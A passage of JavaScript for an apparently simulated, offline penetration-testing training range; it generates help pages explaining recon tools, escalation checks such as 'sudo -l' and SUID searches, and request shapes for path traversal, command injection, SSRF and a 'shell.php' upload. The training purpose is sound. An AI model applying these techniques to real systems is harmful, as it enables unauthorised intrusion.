    }));
    return combinedPages;
  }
  function combinedShellBase() {
    const meta = shellMeta();
    return {
      id: 'all', name: 'MoundShell (all shells)', group: 'This app', icon: meta.icon || '🌐', range: false,
      about: 'Every command from every shell — bash, POSIX sh, Zsh/macOS, Command Prompt and PowerShell — on one terminal, against the same files.',
      commands: []
    };
  }
  function manualShell() {
    const TP = window.TerminalPlayground;
    const baseId = roomShellId();
    const combined = baseId === 'all';
    const base = combined ? null : (TP && Array.isArray(TP.shells) ? (TP.shells.find(s => s.id === baseId) || TP.shells.find(s => s.id === 'bash')) : null);
    const meta = shellMeta();
    const overrides = {
      /* the help window says which shell it belongs to: this one is the moundshell in its active shell type */
      modeName: 'moundshell · ' + meta.name,
      /* the help window's dropdown needs a name for this shell that is not the sandbox shell it is built from */
      helpId: 'moundshell',
      extraCommands: (combined ? combinedCommandPages() : []).concat(moundshellCommands()),
      playNote: 'Runs ' + meta.name + ' on a copy of the app files: reading, listing, writing and deleting all work here, and nothing typed can change the app or any real file on this computer.',
      playHint: 'Type any ' + meta.name + ' command below and press Run. This playground works on a copy of the app, so try a delete or a redirect freely — nothing here can change the app or any real file.',
      prompt: () => helpPrompt(),
      run: text => runHelp(text)
    };
    if (combined) return Object.assign(combinedShellBase(), overrides);
    if (base) return Object.assign({}, base, overrides);
    return Object.assign({ id: baseId, name: meta.name, group: baseId === 'bash' ? 'Unix' : baseId === 'zsh' ? 'macOS' : 'Windows', icon: meta.icon || '🐧', range: false, about: meta.name + ' against this app' }, overrides);
  }
  /* Every help window lists the shells it can read: this app's own moundshell first, then the sandbox shells the
     playground lends. The window always opens on the shell it was opened from; the list only changes what you read. */
  function manualChoices() {
    const TP = window.TerminalPlayground;
    const shells = TP && Array.isArray(TP.shells) ? TP.shells : [];
    return [{ key: 'moundshell', name: 'moundshell · ' + shellDisplayName(), group: 'This app' }].concat(shells.map(shell => ({
      key: shell.id, name: shell.name, group: shell.range ? 'Security ranges' : shell.group || 'Sandbox shells'
    })));
  }
  /* The help window's search can look through this shell and every sandbox shell at once. The moundshell's shell
     object is made once and kept, so searching never rebuilds the help playground underneath. */
  let helpShellObject = null;
  function manualAllShells() {
    const TP = window.TerminalPlayground;
    const shells = TP && Array.isArray(TP.shells) ? TP.shells : [];
    if (!helpShellObject) { try { helpShellObject = manualShell(); } catch (e) { helpShellObject = null; } }
    return [{ key: 'moundshell', name: 'moundshell · ' + shellDisplayName(), shell: helpShellObject }]
      .concat(shells.map(shell => ({ key: shell.id, name: shell.name, shell })))
      .filter(item => !!item.shell);
  }
  function manualFor(shellKey) {
    const TP = window.TerminalPlayground;
    const shells = TP && Array.isArray(TP.shells) ? TP.shells : [];
    /* moundshell shares bash's id, because that is the shell it is: only an explicit sandbox id lends the other one */
    if (!shellKey || shellKey === 'moundshell') { buildManualRoom(); return manualShell(); }
    return shells.find(shell => shell.id === shellKey) || manualShell();
  }
  /* ---- target help: the commands that work on the engagement in front of you ------------------------------------ */
  /* A page about this target, not a walkthrough of it. It names the host, the floor and the session the shell is in,
     and explains every command the range answers to there — what each one does to this target, why an engagement uses
     it, and the switches this floor really implements. It never prints the path, credentials, payloads or flags: the
     shell's own `hint` and `guide` are the deliberate answers, and they stay in the shell where the learner asks for
     them. Sections are <details> so each one folds away instead of pushing the others off the page. */
  function targetGuidePage() {
    if (!breach || targetHelpOff()) return null;
    let s = {};
    try { s = breach.snapshot ? (breach.snapshot() || {}) : {}; } catch (e) { s = {}; }
    const host = s.host || (breachItem && breachItem.host) || 'the target';
    const ip = s.ip || '';
    const brand = s.brand || (breachItem && breachItem.title) || host;
    const floor = Number(s.depth) || 1;
    const objectives = Array.isArray(s.objectives) ? s.objectives : [];
    const done = objectives.filter(o => o && o.done).length;
    const total = objectives.length;
    const session = s.rooted ? 'a root shell on the box' : s.remote ? 'a shell on the box as the web account' : 'the web app';

    const p = text => '<p>' + text + '</p>';
    const ul = items => '<ul style="margin:6px 0 10px 20px">' + items.map(item => '<li>' + item + '</li>').join('') + '</ul>';
    /* What to look for, per command, read from this engagement: the floor, the open objective, the session you are
       typing at and the target's own security profile decide which clue matters. Every entry is evidence to collect,
       never a value to copy — the exact answer stays behind hint and guide. */
    const prof = (s && s.sec) || {};
    const ids = new Set(objectives.map(o => o && o.id).filter(Boolean));
    const has = id => ids.has(id);
    const openObjective = objectives.find(o => o && !o.done) || {};
    const shellOpen = !!s.remote, isRoot = !!s.rooted;
    const leaks = Array.isArray(prof.leaks) ? prof.leaks : [];
    const DEFAULT_LOOK = 'A result that differs from what the target does for a request that should have succeeded — and any line you could quote as evidence in the report.';
    const LOOK = {
      help: 'The window itself: this page inside an engagement, the start page outside one, and a single command’s own page for help <command>.',
      status: 'The first objective without a tick. That is the one hint speaks about, and the one whose evidence you should be collecting.',
      targets: 'A host that is not the web app but still answers something: the gateway and the file server are in scope too.',
      libraries: 'A title that matches the page this engagement was started from; another library has different secrets.',
      target: 'Fresh secrets after a switch: every value in loot from the old target is now invalid.',
      map: 'Which surface your floor says it has. A technique the ladder places on a deeper floor will not answer yet.',
      depth: 'The floor number and objective count. If an expected command does nothing, the floor may not add that surface.',
      hint: 'One exact command. Use it to confirm a theory, then read why it works instead of memorising the line.',
      loot: 'A secret or file you have not turned into access yet — and the evidence lines the report will quote.',
      note: 'Nothing in the output; the value is that the note survives reset-target, so it is your memory.',
      report: 'A finding with no quoted evidence, or a fix that does not match the flaw. Those are what a reviewer catches.',
      exploit: 'The whole chain. Treat it as an answer key: run it once, then rebuild the reasoning from the tables above.',
      next: 'Every objective ticked. If it refuses, status shows what is still open.',
      'reset-target': 'New hostnames and secrets on the same lesson; downloaded files no longer match the target.',
      'reset-campaign': 'Floor 1 objectives again — the tutorial chain, not the deeper surfaces.',
      clear: 'Nothing about the engagement changes; this is a screen command.',
      breach: 'You are already inside; the way out is exit or breach end.',
      nmap: 'An open port whose banner does not match the stack the web app claims, a port the default scan omitted, or a service on a host that is not the web app. Record the exact version: later steps must agree with it.',
      whatweb: 'Server and language versions, a session cookie without HttpOnly, a title that does not match the page, or a header naming the framework. The stack decides which family of flaw is worth testing.',
      nikto: 'A path or header finding you can confirm by hand, a robots.txt line naming a route the page never links, or a missing security header. The 403 and 302 lines are more interesting than the 200s.',
      gobuster: 'One route behaving differently from the rest: 403 (exists, refused), 302 (redirects to a sign-in), or a body size that stands out. A route named in robots.txt is the same clue written down.',
      ffuf: 'One route behaving differently from the rest: 403 (exists, refused), 302 (redirects to a sign-in), or a body size that stands out. A route named in robots.txt is the same clue written down.',
      dirb: 'One route behaving differently from the rest: 403 (exists, refused), 302 (redirects to a sign-in), or a body size that stands out. A route named in robots.txt is the same clue written down.',
      dirbuster: 'One route behaving differently from the rest: 403 (exists, refused), 302 (redirects to a sign-in), or a body size that stands out. A route named in robots.txt is the same clue written down.',
      dig: 'Only names in the range resolve, so NXDOMAIN is itself the answer. A name resolving to a host that targets does not list is the interesting case.',
      host: 'Only names in the range resolve, so “not found” is itself the answer. A name resolving to a host that targets does not list is the interesting case.',
      nslookup: 'Only names in the range resolve, so NXDOMAIN is itself the answer. A name resolving to a host that targets does not list is the interesting case.',
      whois: 'The range domain’s own record confirms which name is in scope; anything else answering is out of scope by design.',
      searchsploit: 'A product and version that exactly matches a banner you saw — not a similar product. Prerequisites matter more than the title.',
      msfconsole: 'Module names that describe the flaw family you already found; the range refuses to hide the chain behind a module.',
      ms: 'Module names that describe the flaw family you already found; the range refuses to hide the chain behind a module.',
      hydra: 'A message about no wordlist or no rate limit. On a real engagement a lockout message means stop, not retry harder.',
      medusa: 'A message about no wordlist or no rate limit. On a real engagement a lockout message means stop, not retry harder.',
      patator: 'A message about no wordlist or no rate limit. On a real engagement a lockout message means stop, not retry harder.',
      curl: () => 'Status, headers and body changing with the method, a parameter, a cookie or a header — and the same request answering differently once a session is carried. Compare two requests; one 200 proves little.' +
        (prof.sqliLogin === false ? ' This target’s sign-in is parameterised, so a quote in a parameter changing nothing is the expected result here — look for the readable configuration file the scan names instead.' : ''),
      wget: 'A saved byte count that matches the body, or a 4xx that saved nothing. The transcript names the resolving address, which confirms the host in scope.',
      unzip: 'Entries that should never be web-served: environment or config files, deploy notes, database dumps, keys. The file list is a finding before the contents are.',
      strings: 'A key, token, password or hostname inside a file that is not meant to be text. Note the exact string and the file it came from.',
      base64: 'A decoded value that has structure — JSON, key=value, a token — rather than the fact that decoding succeeded. If it still looks random, it is compressed or encrypted.',
      xxd: 'A file header that says what the file really is (PK for a zip, %PDF), whatever its name claims.',
      jq: 'A field the page did not show you: role, id, token, internal host. The JSON is evidence of what the API treats as private.',
      john: 'A recovered password only when the hash is the one this floor planted; any other hash is a wordlist miss. Note the algorithm and why it was fast to attack.',
      hashcat: 'The same recovery with a mode number. If the mode does not match the hash length, the tool is answering the wrong question.',
      jwt: 'A payload whose role or subject is not the account you signed in as, and a header naming the algorithm. The signature still has to validate against the server’s key.',
      id: 'A group that maps to root on this box (a container runtime, an admin group, a log reader) — and a user that matches the shell you think you are in.',
      whoami: 'A user that matches the shell you think you are in. A surprise here means a different session than the one you opened.',
      groups: 'A group that maps to root by design. Membership is the finding; the exploit has to use what that group actually permits.',
      hostname: 'A machine name that agrees with the banner the scan showed. Disagreement means you are on a different host than you think.',
      uname: 'A kernel or distribution string you can compare with the package and service versions seen from outside.',
      pwd: 'A directory inside the web root, or one your account can write, when you expected to be somewhere else.',
      cd: 'A directory that is readable when it should not be: home directories, /opt, /tmp and the web root are the usual ones.',
      ls: 'Permissions and owners that differ from their neighbours: world-writable scripts, dotfiles, backups, a SUID bit. Long listings are where most escalation evidence starts.',
      cat: 'A configuration value another part of the system trusts: a password, a signing key, an admin route, a database host. Note the file path as evidence.',
      head: 'The first lines of a log or configuration: enough to identify the format and owner without reading everything.',
      tail: 'The most recent lines of a log or history: what ran, as whom, and what failed.',
      grep: 'The one matching line, not the whole file. Search for words such as pass, key, secret, admin or token, then read the surrounding line for context.',
      find: 'A root-owned binary you can run with arguments, or a world-writable file a root job uses. A SUID bit alone is not a path; what the program does with its input is.',
      ps: 'A process running as root that reads a file or script you can write, or a command line that names a configuration path.',
      ss: 'A listener bound only to localhost: reachable from the box, not from the web range. That is the reason to be in the shell.',
      env: 'Credentials, internal hostnames or debug flags in the environment of the web account.',
      crontab: 'A schedule running as root that calls a script or reads a file your account can change. Compare the owner and mode of that file with your own rights.',
      sudo: 'In sudo -l: a NOPASSWD entry, a permitted interpreter or package tool, or a command whose own options let it run something else. In sudo <cmd>: whether it really ran as root, proven by id.',
      su: 'An authentication failure is information: the credential you tried does not belong to that account. Do not retry blindly.',
      echo: 'A file your account can write and whose owner runs it later. The write itself proves nothing; the schedule running it does.',
      exit: 'The prompt returning to the web range. If it does not, you are still inside the box session.',
      logout: 'The prompt returning to the web range. If it does not, you are still inside the box session.',
      sqlmap: 'A payload list and a dumped table, or the honest “does not appear to be injectable” when the target is parameterised. Its claim is a lead: reproduce the request by hand.',
      lfi: 'A file from outside the folder the route should serve, and the exact path you quoted as evidence.',
      backup: 'The entry list before the contents: configuration, keys and deploy notes are the finding.',
      upload: 'The stored file executing, not merely saving. A saved upload is not a shell until the server runs it.',
      git: 'A path answering with repository metadata instead of a page — history and source nobody meant to serve.'
    };
    const lookKey = value => String(value || '').toLowerCase().replace(/[^a-z0-9]+/g, ' ').trim().split(/\s+/)[0] || '';
    const lookFor = value => {
      const entry = LOOK[lookKey(value)];
      const text = typeof entry === 'function' ? entry() : entry;
      return text || DEFAULT_LOOK;
    };
    const cmdTable = rows => '<table class="tpg-switch-table"><thead><tr><th>Command</th><th>What it does to this target</th><th>Why an engagement uses it</th><th>What to look for here</th></tr></thead><tbody>' +
      rows.map(row => '<tr><td><code>' + esc(row[0]) + '</code></td><td>' + esc(row[1]) + '</td><td>' + esc(row[2]) + '</td><td>' + esc(lookFor(row[0])) + '</td></tr>').join('') + '</tbody></table>';
    const swTable = rows => '<table class="tpg-switch-table"><thead><tr><th>Switch</th><th>What it changes</th><th>When it matters</th></tr></thead><tbody>' +
      rows.map(row => '<tr><td><code>' + esc(row[0]) + '</code></td><td>' + esc(row[1]) + '</td><td>' + esc(row[2]) + '</td></tr>').join('') + '</tbody></table>';
    const table = (heads, rows) => '<table class="tpg-switch-table"><thead><tr>' + heads.map(h => '<th>' + esc(h) + '</th>').join('') + '</tr></thead><tbody>' +
      rows.map(row => '<tr>' + row.map(cell => '<td>' + cell + '</td>').join('') + '</tr>').join('') + '</tbody></table>';
    const sec = (title, lead, body) => '<details><summary><b>' + esc(title) + '</b>' +
      (lead ? ' <span class="small mute">' + esc(lead) + '</span>' : '') + '</summary>' +
      '<div style="padding:4px 0 12px">' + body + '</div></details>';

    /* The next commands, in the order this state makes them useful. Each line is a suggestion the learner judges — never
       the route, credential or escalation line itself, which stay behind hint and guide. */
    const nextRows = (isRoot
      ? [
        ['id', 'Confirm the root shell instead of assuming it: the escalation is only proven by the account you are running as now.', 'The line the report quotes as escalation proof.'],
        ['loot  ·  cat <the staff flag file>', 'loot lists what the floor has already yielded; the staff flag is the target’s own evidence of full compromise.', 'The engagement’s impact, in the target’s own artefact.'],
        ['report', 'Every ticked objective becomes severity, evidence and a fix, including the setting that allowed the escalation.', 'The deliverable, written from the target’s real state.'],
        ['next', 'Accepted only when every objective is ticked; it opens the next floor with fresh secrets.', 'A deeper surface rather than the same lesson again.'],
        ['hint', 'If next refuses, status shows the open objective and hint names its one line.', 'The single step you are missing.']
      ]
      : shellOpen
        ? [
          ['id  ·  whoami  ·  groups', 'The account decides what every later command may read; group membership is often the whole path.', 'The rights you actually have.'],
          ['ls -la  ·  find / -perm -4000 2>/dev/null', 'Modes and owners in the places that matter, then the programs that run with their owner’s rights.', 'What you may write, and what runs as someone else.'],
          ['sudo -l', 'One command that lists everything the box delegates — and whether a password is needed.', 'A permitted command, or the proof that there is none.'],
          ['ps  ·  ss  ·  crontab -l', 'What is running, as whom, what it listens on, and what runs on a schedule.', 'A root job or a local listener that web commands cannot reach.'],
          ['cat <the file the listing pointed at>  ·  grep pass <file>', 'Read the configuration or history the listing flagged instead of dumping every file on the box.', 'A credential, a key, or the path the escalation needs.'],
          ['id  ·  report', 'After the escalation: prove it, then write it. Typing alone never ticks an objective.', 'The evidence the report is built from.']
        ]
        : [
          ['status  ·  hint', 'The objective in the target’s words, then one concrete line when a theory is ready to be confirmed.', 'What this floor is actually asking for.'],
          ['targets  ·  nmap -sV <ip>', 'Scope first, then the banners that decide which family of flaw is worth testing.', 'A host and port list you can quote.'],
          ['whatweb <url>  ·  nikto -h <host>', 'Fingerprint the stack, then the breadth-first pass that names files and headers without proving anything.', 'The stack, and the routes worth checking by hand.'],
          ['gobuster dir -u <url>', 'Finds pages nothing links to. Read the status: 403 exists, 302 redirects to a sign-in, 404 does not exist.', 'A route the site never offered you.'],
          ['curl -i <url>', 'Read one route properly: status, headers and body length. Then change one thing and send it again.', 'The request/response pair the report will quote.'],
          ['curl -b "<cookie from the sign-in>" <route>', 'Carry the session the app handed you and ask for a resource that is not yours.', 'Whether the app checks ownership, not just sign-in.'],
          ['unzip -l <downloaded file>  ·  strings <file>', 'A file the target hands you is evidence before it is a payload: the entries and printable strings are findings.', 'Configuration, keys and deploy notes you can use next.'],
          ['shell', 'Once a foothold exists, this is the step that changes the prompt to the box itself.', 'Local commands instead of HTTP.']
        ])
      .concat(isRoot || (total && done >= total) ? [['report  ·  next', 'The write-up is the deliverable; next opens only once every objective is ticked.', 'A finished floor and a deeper one.']] : [])
      .concat(prof.sqliLogin === false ? [['curl -s "<route the scan named>"', 'This sign-in is parameterised on purpose, so injection tools will say “not injectable”. The leak the scan names is the way in.', 'Staff credentials the site accepts at its own sign-in route.']] : [])
      .concat(prof.openUsersApi ? [['curl -s "<api route from the scan>"', 'One API route answers without a session; compare it with and without a cookie.', 'An account list, and a field you were not meant to see.']] : [])
      .concat(prof.openIdor ? [['curl -b "<your cookie>" "<object route>/<id you do not own>"', 'Authentication is checked but ownership is not; a different id is the whole test.', 'Someone else’s record, if the bug is really there.']] : [])
      .concat(prof.robotsLeaksAdmin ? [['curl -s "<host>/robots.txt"', 'robots.txt is doing the hiding for the target; a disallowed route no page links to is the one to try.', 'A staff route a scan reports as 403 or 302.']] : []);
    const nextTable = rows => '<table class="tpg-switch-table"><thead><tr><th>Command to try</th><th>Why this one next</th><th>What it opens up</th></tr></thead><tbody>' +
      rows.map(row => '<tr><td><code>' + esc(row[0]) + '</code></td><td>' + esc(row[1]) + '</td><td>' + esc(row[2]) + '</td></tr>').join('') + '</tbody></table>';

    const body = [
      sec('Where you are', 'the target, the floor, and what this page will not tell you',
        p('This engagement is <b>' + esc(brand) + '</b> at <code>' + esc(host) + '</code>' +
          (ip ? ' (<code>' + esc(ip) + '</code>)' : '') + '. You are on floor ' + esc(String(floor)) +
          (total ? ' with ' + esc(String(total)) + ' objective' + (total === 1 ? '' : 's') + ', ' + esc(String(done)) + ' ticked' : '') +
          ', typing at ' + esc(session) + '.') +
        p('Every host, account, secret, file and page behind it is invented inside this page. No socket is opened, no real site is contacted, and the page you imported is never changed.') +
        p('<b>This page does not print the answer.</b> It explains what each command does here, why you would use it and what its switches change — not the path, credential, payload or flag for this floor. When you want the exact next line, <code>hint</code> gives one concrete step and <code>guide</code> gives the whole walkthrough; those are the deliberate answers, kept in the shell.')),

      sec('What to look for on this floor', 'the evidence this engagement is built to leave',
        (openObjective.text
          ? p('<b>Start with the first open objective:</b> ' + esc(openObjective.text) + '. The command tables below say what evidence that step leaves; <code>hint</code> names one exact line when you are ready to confirm a theory.')
          : p('<b>Every objective is ticked on this floor.</b> What is left is the write-up: <code>report</code> turns each ticked objective into evidence and a fix, and <code>next</code> opens the next floor with fresh secrets.')) +
        ul([].concat(
          shellOpen ? ['<b>You are already on the box.</b> The evidence is local now: <code>id</code>, <code>sudo -l</code>, file modes and schedules. Web commands still run, but the answers that matter are inside the shell.'] :
            ['<b>You are at the web range.</b> Evidence is a request and its response: status, headers, body length and whether the answer changes when you change one thing.'],
          isRoot ? ['<b>You are root.</b> What remains is proof: the flag file, the exact command that escalated, and a fix that removes the convenience setting rather than hiding it.'] : [],
          prof.sqliLogin === false ? ['<b>This site’s sign-in is parameterised on purpose.</b> An injection tool will report “not injectable” — that is the correct answer here. Look for the configuration or credential file the scan names, then use those staff credentials on the site’s own sign-in route.'] : [],
          prof.openUsersApi ? ['<b>One API route answers without a session.</b> Find it in a scan, compare it with and without a cookie, and note the field you were not meant to see.'] : [],
          prof.openIdor ? ['<b>One object route checks authentication but not ownership.</b> A request for an id that is not yours answering 200 is the finding; an id you own proves nothing.'] : [],
          prof.robotsLeaksAdmin ? ['<b>robots.txt is doing the hiding for you.</b> A route named there that no page links to is the one a scanner reports as 403 or 302.'] : [],
          leaks.length ? ['<b>A readable file is part of this target’s story.</b> The scan names the kind of file; read it for credentials and configuration before trying to force an input.'] : [],
          has('backup') ? ['<b>This floor adds an archive.</b> Its value is in the file list before the contents: configuration, signing keys and deploy notes are the usual entries.'] : [],
          has('ssrf') ? ['<b>This floor adds a server-side fetch.</b> The signal is the server making a request you did not make, and the answer containing something only the server can reach.'] : [],
          has('cmdi') ? ['<b>This floor adds command injection.</b> The signal is output from a second command inside a response that should only contain a network result.'] : [],
          has('git') ? ['<b>This floor adds an exposed repository.</b> The signal is a path that answers with repository metadata instead of a page.'] : [],
          has('ssh') ? ['<b>This floor adds SSH.</b> A password or key found in configuration is the entry; a refused connection on the published ports is not.'] : [],
          ['<b>Across every command,</b> evidence is a request and response pair you can quote, with the command that produced it. A tool’s own claim (“injectable”, “vulnerable”) is a lead until you reproduce it by hand.']
        ))),

      sec('What to try next', 'an order to work in, and the commands that take each step',
        (isRoot
          ? p('You are root on the box, so the remaining steps are proof and paperwork, not exploitation.') +
            ul([
              '<b>Prove it.</b> <code>id</code> after the escalation is the difference between a claim and a finding; quote it beside the command that got you there.',
              '<b>Capture the target’s own proof.</b> <code>loot</code> lists what the floor has yielded; the staff flag is the target’s evidence that the box is fully compromised.',
              '<b>Write the finding.</b> <code>report</code> turns each ticked objective into severity, evidence and a fix — including the convenience setting that let you escalate.',
              '<b>Move on when it is ticked.</b> <code>next</code> opens the next floor with fresh hosts and secrets.'
            ])
          : shellOpen
            ? p('You have a shell, so the next steps are local. Work down the list and let each answer choose the next step.') +
              ul([
                '<b>Prove the session.</b> <code>id</code>, <code>whoami</code> and <code>hostname</code> before anything else: the account decides what every later command may see.',
                '<b>Read what you can write.</b> <code>ls -la</code> in your home, the web root, <code>/opt</code> and <code>/tmp</code>. Permissions and owners are the escalation material.',
                '<b>Ask what the box delegates.</b> <code>sudo -l</code> first, then <code>find / -perm -4000</code>: a permitted interpreter or package tool is a shell as its owner.',
                '<b>Look at what runs by itself.</b> <code>ps</code>, <code>ss</code> and <code>crontab -l</code>: a root job reading a file you can write is a path, not a lottery.',
                '<b>Escalate, then prove it.</b> <code>id</code> again after the step; a privilege claim without it is a guess.',
                '<b>Write it down.</b> <code>note</code> and <code>loot</code> while it is fresh, and <code>report</code> once the floor is ticked.'
              ])
            : p('You are at the web range, so the next steps are recon, one proven observation, then access. Work down the list; each answer decides the next step.') +
              ul([
                '<b>Read the objective before the network.</b> <code>status</code> says what this floor wants; <code>hint</code> names one concrete line for the first open objective once a theory is ready to confirm.',
                '<b>Map scope, then services.</b> <code>targets</code> lists the addresses, <code>nmap -sV</code> adds banners, <code>whatweb</code> describes the app. Do not test a technique the banners rule out.',
                '<b>Find the route nothing links to.</b> <code>nikto</code> and <code>gobuster dir</code> produce a list, not a finding: 403 means it exists, 302 sends you to a sign-in, 404 is a dead end.',
                '<b>Prove one thing by hand.</b> Two <code>curl -i</code> requests that differ in one parameter, cookie or method. That pair is the evidence; a tool saying “vulnerable” is only a lead.',
                '<b>Turn evidence into access.</b> A session from the sign-in, a credential from a leaked configuration file, or an upload route that executes what it stores. <code>shell</code> opens the box once a foothold exists.',
                '<b>Record as you go.</b> <code>note</code> and <code>loot</code> cost one line each and become the report; <code>exploit</code> checks a chain you have already written down, it does not start one.'
              ])) +
        p('<b>Commands to try next, in this order</b>') +
        nextTable(nextRows) +
        p('A step that answers nothing is still an answer: a route that does not exist, a scan that finds the same ports, a sign-in that refuses you. Move to the next step rather than repeating the same request with a different switch.')),

      sec('How this shell reads a line', 'quotes, pipes, chains and switches',
        p('The first word is the command; everything after it is what the command works on or how it should behave.') +
        ul([
          '<b>Quotes keep a value together.</b> A URL with a space or an ampersand belongs inside double quotes, or the shell reads the rest as a new command.',
          '<b>A pipe <code>|</code></b> hands the output on its left to the command on its right, so <code>nmap … | grep open</code> filters the scan instead of reading a file.',
          '<b>A double ampersand <code>&amp;&amp;</code></b> runs the second command only when the first one worked. This range runs both halves of a chain in order.',
          '<b>A switch</b> starts with a dash and changes <i>how</i> a command works, never <i>what</i> it works on. <code>-v</code> and <code>-V</code> are different switches in most tools, so read the table for the tool you are using.',
          'Words in angle brackets such as <code>&lt;host&gt;</code> are placeholders you replace; they are never typed literally.'
        ]) +
        p('A command that succeeds quietly still tells you something: the exit status is the shell’s short answer, and an empty result is evidence too.')),

      sec('The range’s own commands', 'targeting, objectives, notes and the campaign',
        p('These are not programs on the box. They belong to the simulated engagement and keep its targets, objectives, loot and notes. Typing <code>help</code> inside the engagement opens this page, which is the whole of the range’s old one-screen help plus the long form.') +
        p('Every moundshell command still works while an engagement is open: <code>ls</code>, <code>cd</code>, <code>cat</code>, <code>grep</code>, <code>echo</code>, <code>python</code>, <code>pip</code>, <code>git</code> and the rest are answered by the mound shell, and the range only takes the names it owns.') +
        cmdTable([
          ['help', 'Opens this help window at this page while an engagement is open.', 'The reminder when a name has slipped; outside a range it opens the window’s start page.'],
          ['status  ·  objectives', 'The objective list for this floor, with the ones the target has really reached ticked.', 'The definition of done. Nothing ticks by typing a command alone.'],
          ['targets  ·  hosts', 'Every address in scope and the host the web app answers on.', 'Scope before scanning: an address that is not here answers nothing.'],
          ['libraries', 'The offline pages and libraries this browser holds, each one a target you may attack.', 'In this range the thing you break into is material you already own.'],
          ['target <n|slug|host>', 'Makes another library or fake site the target and rolls fresh secrets on the same floor.', 'Practise the same technique on a different target without changing floor.'],
          ['map', 'The campaign ladder: what each deeper floor adds.', 'Decide whether to go deeper or repeat this floor.'],
          ['depth  ·  rank', 'Which floor you are on, its tier and how many objectives it holds.', 'Keeps the difficulty in view.'],
          ['hint', 'The next concrete command for the objective in front of you.', 'A deliberate answer when you are stuck — use it after you have formed a theory.'],
          ['loot  ·  notes', 'The secrets and downloaded files collected so far, plus your own notes.', 'Your evidence bag: what can be reused and what belongs in the report.'],
          ['note <text>', 'Adds a line to the engagement’s notes.', 'Write down what you observed and why it matters while it is fresh.'],
          ['report  ·  findings  ·  vulns', 'Every ticked objective as a finding: severity, evidence and fix.', 'The deliverable a real engagement exists to produce.'],
          ['exploit  ·  autopwn', 'Prints the whole chain for this floor, step by step.', 'A spoiler and a revision aid — try the chain by hand first.'],
          ['next  ·  advance', 'Closes a floor only when every objective is ticked, then opens the next with new secrets.', 'Progress, not an escape from an unfinished objective.'],
          ['reset-target', 'Rebuilds this floor with fresh hosts, secrets and flags.', 'Start the same lesson again without carrying the old answers.'],
          ['reset-campaign', 'Returns to floor 1.', 'Back to the tutorial engagement.'],
          ['clear', 'Clears the screen only; nothing about the engagement changes.', 'Tidy the transcript without losing state.'],
          ['breach', 'Says you are already inside the engagement and lists the way out.', 'A reminder that exit leaves the range.']
        ])),

      sec('The floors, and the bug each one adds', 'what the ladder opens, and the shape of the request that reaches it',
        p('Each deeper floor hands the engagement one more surface, chosen from the target’s own security plan. <code>map</code> says what the ladder adds and <code>depth</code> says where you are. This table is the shape of each surface; whether <i>this</i> target has it is what the scan tells you.') +
        table(['Surface · floor', 'The shape of the request', 'What it is for here', 'What to look for'], [
          ['<code>lfi</code> · 2+', '<code>?file=../../..</code> on the download route', 'Read a file the route was never meant to serve.', 'A file from outside the folder the route should serve, and the path you can quote.'],
          ['<code>backup</code> · 3+', '<code>/backup.zip</code> in the web root', 'A copy of the site nobody meant to publish.', 'The entry list first: configuration, keys, deploy notes. Rotate what it exposes.'],
          ['<code>ssrf</code> · 3+', '<code>/fetch?url=…</code> on a link-preview route', 'Make the server fetch an address you cannot reach.', 'Something only the server can reach: its own localhost, its metadata service.'],
          ['<code>cmdi</code> · 4+', '<code>/ping?host=…</code>', 'A shell string built from input runs a second command.', 'Output the response should never contain — a second command’s answer.'],
          ['<code>git</code> · 5+', '<code>/.git/config</code> and the rest of the repository', 'Source and history left readable in the web root.', 'A path that answers with repository metadata instead of a page.'],
          ['<code>upload</code> → shell', '<code>POST /upload?file=shell.php</code>, then a request for the stored file', 'A request becomes code, and code becomes a session.', 'The uploaded file executing, not merely saving.']
        ]) +
        p('Deeper floors keep every earlier surface, so a step that answered nothing on floor 2 can be the whole engagement on floor 4. The exact request for this target — the routes that really exist and the payload — is what <code>hint</code> gives when you ask for it.')),

      sec('Recon: what is there, before anything is touched', 'nmap, whatweb, nikto, gobuster, DNS',
        p('Recon produces evidence, not access. Each command answers one question; read the answer before choosing the next move. Notice the difference between a route that does not exist (404), one that exists and refuses you (403), and one that redirects (302) — that difference is the finding.') +
        cmdTable([
          ['nmap <ip|cidr>', 'Which addresses in this range answer, and which of the common ports are open.', 'Scope, and the first map of the target.'],
          ['nmap -sV <ip>', 'The same scan with the service and version banner for every open port.', 'Banners decide which technique is even possible.'],
          ['nmap -p- <ip>', 'Scans all 65535 ports instead of the usual set.', 'Finds a service a default scan leaves out.'],
          ['nmap -sn <cidr>', 'A ping sweep: who answers, no port scan.', 'A fast map of the network.'],
          ['nmap -Pn <ip>', 'Treats the host as up even when ping is filtered.', 'For a host that hides from ping but still serves traffic.'],
          ['nmap --script <name> <ip>', 'Runs one simulated NSE script and prints its findings.', 'Turns a port list into specific things to test.'],
          ['whatweb <url>', 'Server, language, framework, cookies, title and headers.', 'Tells you the stack, so you test the right family of flaws.'],
          ['nikto -h <host>', 'A breadth-first pass of common web findings: exposed files, headers, routes.', 'Suggestions for where to look; not proof that a flaw is exploitable.'],
          ['gobuster dir -u <url>', 'Tries a wordlist of paths and prints the status code for each.', 'Finds pages nothing links to. A 403 proves the route exists; a 302 sends you elsewhere.'],
          ['ffuf  ·  dirb  ·  dirbuster', 'The same directory search under the other familiar names.', 'Practise with the tool you already know.'],
          ['dig <name>  ·  host  ·  nslookup', 'Resolves a name inside the range to its address.', 'Confirms which host you are really talking about.'],
          ['whois <domain>', 'The registration record for the range’s own domain.', 'Naming and ownership context; nothing outside the range answers.'],
          ['searchsploit [term]', 'Searches the offline exploit index by product or version.', 'Connects a banner to public knowledge — read it critically.'],
          ['msfconsole  ·  msf', 'A stub console: search lists modules and explains why the chain is taught by hand.', 'Tool familiarity without hiding the steps.'],
          ['hydra  ·  medusa  ·  patator', 'Explains that the range has no password list and no rate limit to race.', 'A reminder that brute force is slow, noisy and rarely the first move.']
        ]) +
        p('<b>Switches of the recon tools</b>') +
        swTable([
          ['-sV', 'Adds version detection to a scan.', 'Before choosing an exploit family.'],
          ['-p-  ·  -p <list>', 'All ports, or exactly the ports you name (for example -p 80,443).', 'Focus a scan, or widen one when the default result is thin.'],
          ['--script <name>', 'Runs the named NSE check; the equals form --script=<name> works too.', 'Ask one specific question instead of scanning everything.'],
          ['-sn  ·  -Pn', 'Ping only, or skip ping and assume the host is up.', 'Map a network, then scan a host that hides.'],
          ['-oN <file>  ·  -oX <file>', 'Accepted for habit; this range prints its report on screen.', 'You will not find the file afterwards — copy the output if you need it.'],
          ['dir -u <url> (gobuster)', 'Directory mode against one URL.', 'The only mode this simulated gobuster implements.'],
